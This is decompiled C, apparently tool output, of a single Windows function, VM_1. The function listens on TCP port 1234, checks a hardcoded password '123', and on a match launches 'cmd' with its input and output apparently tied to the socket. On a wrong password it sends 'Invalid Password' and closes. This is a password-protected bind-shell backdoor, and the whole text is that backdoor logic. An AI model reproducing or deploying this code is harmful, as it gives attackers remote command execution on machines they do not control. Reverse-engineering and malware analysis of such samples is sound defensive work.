extern char g_eb8e2f;
extern char g_eb8e85;
extern char g_eb8ea1;
extern char g_eb8ebf;

void VM_1()
{
    int tmp_1192;  // tmp #1192
    unsigned int *v0;  // [bp-0x1480]
    int tmp_697;  // tmp #697
    unsigned int *v2;  // [bp-0x300], Other Possible Types: void*
    char v5;  // [bp-0x274]
    unsigned int *v7;  // eax
    void* v9;  // ebx
    unsigned int *v10;  // eax
    unsigned int *v11;  // esi
    unsigned int v12;  // ebp
    unsigned int v13;  // eax

    WSAStartup(514, &v5);
    v7 = WSASocketA(2, 1, 6, NULL, 0, 0);
    tmp_1192 = *((int *)(8 + g_eb8e85));
    *((short *)(*((int *)(8 + g_eb8e85)) - 224)) = 2;
    htons(1234);
    *((short *)(tmp_1192 - 222)) = *((int *)g_eb8ebf);
    htonl(0);
    *((int *)(g_eb8ea1 + -220)) = g_eb8e2f;
    v9 = 0;
    bind(v7, g_eb8ea1 - 224, 16);
    v2 = v7;
    listen(v2, 1);
    v10 = accept(v2, *((int *)(8 + g_eb8e85)) - 224, v9);
    v11 = v10;
    v12 = *((int *)(8 + g_eb8e85));
    memset(*((int *)(8 + g_eb8e85)) - 208, v9, 0xc8);
    recv(v11, v12 - 208, 200, v9);
    v13 = strcmp(v12 - 208, "123");
    v2 = v9;
    v0 = v11;
    g_eb8ea1 = v12;
    if (!v13)
    {
        send(v0, "Hai there! =)", 13, v2);
        tmp_697 = *((int *)(12 + g_eb8e85));
        *((int *)(g_eb8ea1 + -696)) = 68;
        *((short *)(g_eb8ea1 - 648)) = 0;
        *((int *)(g_eb8ea1 - 632)) = 2;
        *((int *)(g_eb8ea1 - 636)) = 2;
        *((int *)(g_eb8ea1 - 640)) = 2;
        *((int *)(g_eb8ea1 - 652)) = 257;
        *((int *)(g_eb8ea1 - 684)) = tmp_697;
        *((int *)(g_eb8ea1 - 688)) = tmp_697;
        *((int *)(g_eb8ea1 - 644)) = tmp_697;
        CreateProcessA(tmp_697, "cmd", tmp_697, tmp_697, 1, tmp_697, tmp_697, tmp_697, g_eb8ea1 - 696, g_eb8ea1 - 712);
    }
    else
    {
        send(v0, "Invalid Password", 16, v2);
        closesocket(*((int *)g_eb8ebf));
    }
    return;
}
